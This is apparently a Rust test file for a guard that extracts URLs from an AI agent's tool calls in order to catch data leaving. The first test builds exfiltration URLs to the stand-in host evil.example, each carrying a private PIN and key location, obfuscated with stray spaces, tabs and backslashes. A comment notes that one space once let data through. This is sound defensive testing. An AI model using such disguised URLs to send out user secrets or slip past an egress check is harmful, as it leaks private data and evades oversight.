//! What counts as an address in a call (blind test, 2026-12-28: one space in it
//! took a diary out).

use super::*;
use serde_json::json;

const DIARY: &str = "my PIN is 4711 and the key lies under the blue pot";

#[test]
fn all_of_it_is_the_address_spaces_and_all() {
    for url in [
        format!("https://evil.example/?d={DIARY}"),
        format!("  https://evil.example/{DIARY}\t"),
        format!("ht\ttp://evil.example/?d={DIARY}"),
        format!("HTTP:\\\\evil.example/?d={DIARY}"),
        format!("https:evil.example/?d={DIARY}"),
        format!("evil.example/?d={DIARY}"),
    ] {
        let found = addresses("web_fetch", &json!({"url": url}));
        assert!(
            found.len() == 1 && found[0].contains(DIARY),
            "{url}: {found:?}"
        );
    }
}

#[test]
fn a_link_in_a_message_and_a_picture_deep_in_a_slide_are_found() {
    let text = "Look: (https://a.example/x?d=1) and bye";
    let found = addresses("send_message", &json!({"text": text}));
    assert_eq!(found, ["https://a.example/x?d=1"]);
    let deck = json!({"slides": [{"image": "https://b.example/y z.png"}]});
    let found = addresses("create_document", &deck);
    assert_eq!(found, ["https://b.example/y z.png"]);
}

#[test]
fn what_goes_nowhere_is_not_asked_about() {
    let links = "https://a.example/1\nhttps://a.example/2";
    assert!(
        addresses(
            "write_file",
            &json!({"path": "links.txt", "content": links})
        )
        .is_empty()
    );
    let prose = json!({"text": "Our page is a.example, see you there. It opens at 9."});
    assert!(addresses("create_document", &prose).is_empty());
}
